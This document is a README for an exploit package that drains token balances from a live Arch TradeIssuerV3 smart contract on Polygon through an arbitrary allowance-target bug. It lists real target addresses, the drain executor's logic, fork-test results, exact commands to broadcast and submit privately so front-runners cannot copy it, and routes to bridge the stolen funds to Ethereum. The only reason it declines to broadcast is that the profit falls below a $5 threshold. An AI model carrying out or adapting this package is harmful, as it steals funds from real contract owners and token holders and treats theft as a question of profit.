# EX-41 broadcast package — Arch TradeIssuerV3 arbitrary `_allowanceTarget` (Polygon)

**Verdict: NO-GO (`no_go`). Do not broadcast for profit.** The bug is real and live at
Polygon block **99463301** (`TradeIssuerV3` `0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A`,
runtime codehash `0x56aaf526ecc2e2a4eaea213e4f3341890bc9b1836ffc184ea3ee3f14d86e4d1c`),
and a fork-verified atomic drain captures all ERC-20 balances (WEB3, CHAIN, fxADDY, fxAEDY,
USDC, USDC.e, WETH, WBTC). Full exit value is **~$1.768 gross** and **~$1.613 net** after
Polygon gas and Relay bridge to Ethereum — below the campaign **$5 GO threshold** and
one-shot/unloopable. The 50 POL native balance at `TradeIssuerV3` is owner-only and is
**not** extractable by this path. This package is complete and guarded for verification and
in case state changes; never broadcast without the explicit double acknowledgement.

## Addresses (Polygon PoS mainnet, chain id 137)

| Role | Address |
|---|---|
| Vulnerable TradeIssuerV3 | `0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A` |
| Owner of TradeIssuerV3 | `0xe560EfD37a77486aa0ecAed4203365BDe5363dbB` |
| ChamberGod (permissionless `createChamber`) | `0x0C9Aa1e4B4E39DA01b7459607995368E4C38cFEF` |
| Registered IssuerWizard | `0x60F56236CD3C1Ac146BD94F2006a1335BaA4c449` |
| Allowed target used (`factory()` returns 32 bytes) | `0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45` (Uniswap SwapRouter02) |
| WEB3 | `0xC4ea087fc2cB3a1D9ff86c676F03abE4F3EE906F` |
| CHAIN | `0x70A13201Df2364B634cb5Aac8d735Db3A654b30c` |
| fxADDY | `0xAb1B1680f6037006e337764547fb82d17606c187` |
| fxAEDY | `0x027aF1E12a5869eD329bE4c05617AD528E997D5A` |
| USDC / USDC.e | `0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359` / `0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174` |
| WETH / WBTC | `0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619` / `0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6` |
| WEB3/WETH active pools | fee 3000 `0x2ffdf61aaf883ac71d806f4ee85c4a4f6c04f4b7`; fee 10000 `0x6d543fbc48d3558d7969ce75685d9c20d411c555` |

Ethereum sibling (not primary; yvUSDT only): `TradeIssuerV2` `0xbbCA2AcBd87ce7A5e01fb56914D41F6a7E5c5a56`,
13,729 yvUSDT raw (6 decimals, PPS 1,156,412 -> 0.01588 USDT) at Ethereum block 26682447.
Polygon TradeIssuerV2 sibling `0x2b13d2b9407d5776b0bb63c8cd144978b6b7ce58`: scam-token dust only.

Explorer links:
- https://polygonscan.com/address/0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A
- https://polygonscan.com/address/0x0C9Aa1e4B4E39DA01b7459607995368E4C38cFEF
- https://polygonscan.com/address/0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45
- https://etherscan.io/address/0xbbCA2AcBd87ce7A5e01fb56914D41F6a7E5c5a56

## Files

- `src/ArchDrainExecutor.sol` — atomic one-transaction executor. Deployment constructor creates
  a fake ERC-20, creates a ChamberGod chamber using the registered `IssuerWizard`, calls
  `TradeIssuerV3.mintFromToken` with 8 instructions that set `_allowanceTarget = executor` and
  `_sellAmount = 1`, pulls every token balance with the granted max allowances, swaps all
  reachable value tokens on Uniswap V3 to WETH/USDC (catching individual swap failures), and
  transfers all proceeds to the payout EOA.
- `script/ArchDrain.s.sol` — Forge script. Reads `PRIVATE_KEY` (broadcast only) and `SENDER`
  (dry-run) from env; run.sh supplies `RPC_URL` via `--rpc-url`. Checks chain id 137,
  TradeIssuer codehash, wizard, allowed target and non-zero WEB3 balance.
- `test/ArchForkVerification.t.sol` — pinned-fork exploit, full-token exit, broadcast executor
  test, and independent negative controls (invalid wizard, disallowed target, owner-only
  native transfer).
- `run.sh` / `submit.sh` — default **dry-run**; chain-id check; codehash/state preflight;
  broadcast requires `CONFIRM_BROADCAST=YES`, `ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_BELOW_5USD`,
  and `PRIVATE_KEY` in env. No keys are stored in any file.
- `unsigned_tx.json` / `calldata.json` — unsigned creation-bytecode transaction template and ABI
  (constructor argument: left-padded payout address). No signature/key material.
- `foundry.toml` and vendored `lib/forge-std/` (not listed as authored).

## Environment variables (names only; never commit values)

```
RPC_URL              # Polygon (chain id 137) read RPC for dry-run preflight + simulation
SENDER               # your EOA for read-only dry-run simulation (PRIVATE_KEY is ignored)
PRIVATE_KEY          # broadcast only; read by the Forge script from env; never echo/store
BROADCAST_RPC_URL    # optional broadcast RPC override; must be chain id 137 and a private route
CONFIRM_BROADCAST    # must be YES to broadcast
ACKNOWLEDGE_NO_GO    # must be YES_I_UNDERSTAND_BELOW_5USD to broadcast
```

No key-bearing RPC URL is present in this package. Load secrets locally from your own env
(`set -a; . ./.env; set +a`) and never paste `PRIVATE_KEY` into shell history or files.

## Exact commands (from this `broadcast/` directory)

```bash
# 1) Default read-only dry-run (no key, no broadcast; uses local-only cheat funding of SENDER)
export RPC_URL="https://<your-polygon-rpc>"   # chain id 137; archive RPC for pinned test
export SENDER="0x000000000000000000000000000000000000c0de"
./run.sh --dry-run

# 2) Pinned fork verification + negative controls (uses RPC_URL; archive RPC recommended for old pin)
export PIN_BLOCK=99463301
forge test --match-contract ArchForkVerificationTest -vv

# 3) Broadcast — NOT RECOMMENDED because verdict is NO-GO; requires explicit double override:
export PRIVATE_KEY="<key-in-env-only>"
export BROADCAST_RPC_URL="<private-polygon-rpc>"
CONFIRM_BROADCAST=YES ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_BELOW_5USD ./submit.sh --broadcast
```

Dry-run on 2026-12-22 at a fresh Polygon block (preflight block 99464498) produced:

```
payout_USDC_delta  2521          (raw 6-dec units = 0.002521 USDC)
payout_WETH_delta  1186820806796454 wei (0.001186820806796454 WETH)
Forge estimated total gas used for script: 6617770
```

Pinned fork test (block **99463301**) produced:

```
executor_gas_used: 5431299
executor_weth_out: 1186808478690836 wei (0.001186808478690836 WETH)
executor_usdc_out: 2521 raw
ti_web3_after: 0       ti_pol_before/after: 50 POL (native untouched)
```

The pinned exact full exit at block 99463301 is **0.001186808478690836 WETH + 0.002521 USDC**
= **~$1.768 gross** using ETH $1487.504 / USDC $0.999844. With dry-run gas 6,617,770 at
275–325 gwei (live base 250 gwei + priority) = **$0.10–$0.12**, net on Polygon ~$1.66; after
Relay WETH→ETH bridge (quote output 0.001170405333161355 ETH, origin gas 0.347267 POL,
relayer fee 0.024415 USDC) net on Ethereum **~$1.61**.

## Preflight checks / abort conditions

`run.sh` aborts before simulation/broadcast if:
1. `RPC_URL` is unset or `cast chain-id` ≠ 137.
2. `TradeIssuerV3` runtime codehash ≠
   `0x56aaf526ecc2e2a4eaea213e4f3341890bc9b1836ffc184ea3ee3f14d86e4d1c`.
3. `ChamberGod.isWizard(IssuerWizard)` ≠ true, `TradeIssuer.isAllowedTarget(SwapRouter02)` ≠ true,
   or `WEB3.balanceOf(TradeIssuerV3)` = 0.
4. Dry-run without `SENDER`.
5. Broadcast without `CONFIRM_BROADCAST=YES`, without
   `ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_BELOW_5USD`, without `PRIVATE_KEY`, or with
   `BROADCAST_RPC_URL` chain id ≠ 137.

The script also aborts on wrong chain id, changed codehash, unregistered wizard, disallowed
router, or zero WEB3 balance. The constructor requires `payout != 0`, chain id 137, and
registered wizard.

## Private mempool / MEV route (Polygon)

- **Do not use the public Polygon mempool.** The exploit grants allowances to the attacker
  contract and pulls tokens atomically; any searcher who sees the constructor calldata in
  public pending traffic can copy/replace `_allowanceTarget` and drain first.
- **Primary exact route:** bloXroute **Polygon Private Transactions** — JSON-RPC endpoint
  `https://api.blxrbdn.com/`, method `polygon_private_tx`, parameter
  `{"transaction":"<raw_signed_tx_without_0x>"}`, `Authorization: <account header>` (free tier
  requires prepaid balance; docs quote **$0.060 attempted / $0.240 landed** per tx at entry tier,
  last verified from bloXroute docs 2026-12-22). Exact submission command pattern (key only in env):
  ```bash
  # Sign with your own wallet/tool; PRIVATE_KEY stays in env and is never written to disk.
  RAW=$(cast mktx --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL" --nonce "$NONCE" \
        --gas-price 300gwei --gas-limit 6600000 --create "$(cat creation_bytecode_with_payout)" )
  curl -s -X POST "https://api.blxrbdn.com/" \
    -H "Authorization: ${BLOXROUTE_AUTH}" -H "Content-Type: application/json" \
    -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"polygon_private_tx\",\"params\":{\"transaction\":\"${RAW#0x}\"}}"
  ```
  (bloXroute's endpoint uses JSON-RPC `polygon_private_tx`, not `eth_sendRawTransaction`;
  `run.sh --broadcast` accepts a private proxy/RPC that exposes standard
  `eth_sendRawTransaction` at `BROADCAST_RPC_URL`. Verify the exact current endpoint/auth and
  pricing with bloXroute before relying on it; that paid step is **UNVERIFIED** here.)
- **Alternative:** Polygon Labs launched a native Private Mempool (April/Aug 2026 reports; free
  tier, single RPC URL swap, direct routing to block producers). Its exact public endpoint URL
  is not published in the documentation we could verify from this workspace, so mark
  **UNVERIFIED**; use it only after confirming the endpoint with Polygon docs. Fallback: run
  your own Bor node with private tx submission / submit directly to a validated private RPC.
- Single atomic deployment tx + private submission removes copycat/sandwich surface. If using a
  public RPC, assume the entire profit is stealable by a copycat.

## Cross-chain funding / repatriation (Ethereum treasury ↔ Polygon)

- **ETH → Polygon gas (POL):** live Relay quote for 0.01 ETH → **265.004212841974508133 POL**
  (`requestId 0x1797901442497641edc402c26df25e9e09154551d57b070dab80b8ff4b6f7ab8`, time ~1 s,
  total impact -$0.067992 = -0.46%, relayer fee 0.000032397224592145 ETH ≈ $0.048, L1 gas
  0.000005098631581248 ETH ≈ $0.008). Minimum output 259.704 POL. There is no capital
  principal to bridge; ~2 POL ($0.11) covers exploit gas; the rest is returnable.
  Fallback: Polygon PoS Portal bridge (Ethereum→Polygon deposit ~10–30 min) or CEX withdrawal
  (KYC, fees likely exceed $0.50 and wipe the profit). Exact repo source of the PoS portal
  address was not re-verified live; use Relay if available.
- **Polygon → Ethereum:** full exit WETH `0.001186808478690836` → Relay quote
  **0.001170405333161355 ETH** on Ethereum (requestId
  `0x1797902596fefd11cb3776a4c9cf85fe7d9203483aa6bb41113203198d15eed1`; see
  `evidence/relay_polygon_weth_to_eth.json`), total impact -$0.026302
  (-1.50%), origin gas 0.347267 POL (~$0.019), relayer fee 0.024415 USDC (~$0.024), fill ~4 s.
  Alongside 0.002521 USDC, net repatriated ~$1.61. Fallback: canonical Polygon PoS bridge
  withdrawal needs checkpoint wait (~1–3 h) plus L1 claim gas ~0.008 ETH ≈ **$12** at 80 gwei,
  which exceeds the entire gross value; CEX route fees also exceed profit. So Relay is the
  only economically viable repatriation path, and even then net is < $5.
- **Gas-token acquisition:** bridge ETH via Relay (above) and receive POL directly on Polygon;
  no WETH unwrap/swap needed. Do not use the 50 POL already in TradeIssuerV3 (owner-only).

## Rollback / failure plan

- If the deployment tx lands, the drain and swaps execute atomically inside the constructor;
  tokens that fail to swap are still transferred to the payout EOA (the contract catches swap
  failures and sweeps all 8 tracked tokens). There is no admin function to call back.
- If the tx reverts, only gas (~$0.10) is lost; no tokens of yours were at risk (capital
  requirement is gas only; fake tokens are self-minted).
- If a partial/botched swap occurs (e.g. a pool moved), the affected token remains in your EOA;
  swap manually into WETH/USDC via Uniswap V3, then bridge with Relay. If a token is blacklisted
  or pools are broken, worst-case loss is the ~$0.10 gas + bridge dust; the incoming tokens
  have no purchase cost.
- If the owner sweeps balances or removes the allowed target before broadcast, the preflight
  abort/codehash check fires or the constructor leaves nothing to pull; gas is lost, state change
  is a NO-GO abort.
- If the Relay bridge fails, hold WETH/USDC on Polygon; retry later or use another intent
  bridge (Across/Socket) when fees < value. Never send a risky amount through the canonical
  bridge given the $12 L1 claim cost.

## Verdict reminder

**NO-GO.** Expected net now **~$1.61** (gross $1.768; Polygon net after gas $1.657; after
Relay bridge $1.613) is far below the binding $5 threshold, the balance is one-shot and not
loopable, and the only remaining native POL is owner-only. Do not broadcast unless you
explicitly understand and accept the loss of gas for a sub-$2 result.
